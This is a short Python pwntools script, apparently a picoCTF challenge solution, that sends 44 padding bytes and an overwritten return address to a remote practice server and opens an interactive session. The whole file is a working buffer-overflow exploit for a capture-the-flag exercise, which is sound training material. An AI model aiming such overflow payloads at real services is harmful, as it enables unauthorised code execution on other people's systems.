from pwn import *

io = remote("saturn.picoctf.net",62768)

# io = process("./vuln (1)")

payload = b'A'*44 + b'\xf6\x91\x04\x08' + b'\n'
io.send(payload)
io.interactive()
